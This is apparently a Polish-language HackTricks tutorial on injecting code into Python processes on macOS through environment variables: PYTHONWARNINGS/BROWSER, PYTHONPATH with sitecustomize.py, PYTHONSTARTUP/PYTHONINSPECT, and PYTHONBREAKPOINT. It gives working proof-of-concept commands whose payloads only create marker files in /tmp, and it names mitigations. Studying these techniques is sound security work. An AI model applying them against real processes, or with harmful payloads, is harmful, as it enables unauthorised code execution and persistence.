# <span class="translation-source-anchor" id="macos-python-application-injection"></span>Wstrzykiwanie kodu do aplikacji Python w systemie macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>Za pomocą zmiennych środowiskowych `PYTHONWARNINGS` i `BROWSER`

Jeśli osoba atakująca może kontrolować środowisko procesu Pythona, połączenie zmiennych `PYTHONWARNINGS` i `BROWSER` może doprowadzić do wykonania polecenia, gdy Python zaimportuje moduł `antigravity` podczas przetwarzania spreparowanej opcji ostrzeżenia. Technika ta wykorzystuje fakt, że `antigravity` otwiera adres URL za pomocą modułu Pythona `webbrowser`, który respektuje zmienną środowiskową `BROWSER`.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>Za pomocą `PYTHONPATH` i `sitecustomize.py`

Podczas zwykłego uruchamiania moduł Pythona `site` dodaje ścieżki specyficzne dla witryny, a następnie próbuje zaimportować moduł o nazwie `sitecustomize`. Umieszczając katalog dostępny do odczytu dla osoby atakującej na początku `PYTHONPATH`, osoba kontrolująca środowisko procesu może sprawić, że Python zaimportuje ładunek przed skryptem docelowym. Flaga `-S` wyłącza automatyczną inicjalizację `site`, a tryb izolowany (`-I`) ignoruje `PYTHONPATH` i implikuje opcje `-s` oraz `-E`.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

Informacje o trwałym działaniu za pośrednictwem zapisywalnego katalogu witryny użytkownika, zamiast odziedziczonego `PYTHONPATH`, znajdziesz w artykule [Pliki startowe Pythona: `.pth`, `.start` i `usercustomize`](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize).

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>Za pomocą `PYTHONINSPECT` i `PYTHONSTARTUP` po wykonaniu skryptu

W CPythonie 3.13 i nowszych skrypt uruchomiony z `PYTHONINSPECT=1` po zakończeniu przechodzi do trybu interaktywnego. Jeśli standardowe wejście jest terminalem, a PyREPL jest dostępny, ta sesja wykonuje plik wskazany przez `PYTHONSTARTUP` **po** skrypcie docelowym, a przed wyświetleniem znaku zachęty. Osoba atakująca, która kontroluje zarówno odziedziczone zmienne, jak i dostępny do odczytu plik startowy, może więc uruchomić kod w procesie docelowym bez modyfikowania jego skryptu. Jest to wyzwalacz uruchamiany po skrypcie, a nie standardowy mechanizm przechwytywania podczas uruchamiania.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

Ten łańcuch nie wykonuje pliku startowego w starszych wersjach CPythona, gdy standardowe wejście nie jest terminalem ani gdy `PYTHON_BASIC_REPL` wymusza podstawowy REPL. Opcje `-E` i `-I` ignorują zmienne `PYTHON*`. Zanim skorzystasz z tej ścieżki, sprawdź rzeczywisty interpreter i kontekst terminala.<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>Za pomocą `PYTHONBREAKPOINT`

Od Pythona 3.7 (PEP 553) wbudowana funkcja `breakpoint()` importuje i wywołuje obiekt wskazywany przez `sys.breakpointhook`, a cel ten jest pobierany ze zmiennej środowiskowej **`PYTHONBREAKPOINT`** (`package.module.callable`). Import wskazanego modułu i wywołanie funkcji odbywają się jeszcze przed normalnym uruchomieniem debugera, więc osoba atakująca, która kontroluje środowisko procesu wykonującego `breakpoint()` (co często zdarza się w skryptach konserwacyjnych i debugujących, a czasem także w ścieżkach produkcyjnych), może wykonać kod.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

W odróżnieniu od `PYTHONWARNINGS`/`PYTHONPATH`, ta metoda wymaga, aby cel rzeczywiście dotarł do wywołania `breakpoint()`, ale działa też wyłącznie przez **efekty uboczne importu** wskazanego modułu (wskaż dowolny moduł, który można zaimportować — na przykład umieszczony na początku `PYTHONPATH` — którego kod jest wykonywany na najwyższym poziomie). Ustawienie `PYTHONBREAKPOINT=0` całkowicie wyłącza ten mechanizm.



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Hakowanie za pomocą zmiennych środowiskowych - elttam](https://www.elttam.com/blog/env/)
- [2] [site — zaczep konfiguracji specyficznej dla witryny](https://docs.python.org/3/library/site.html)
- [3] [Python — wiersz poleceń i środowisko](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — wbudowana funkcja breakpoint() i PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [Obsługa REPL interpretera CPython (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [Uruchamianie pliku startowego PyREPL w CPythonie (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
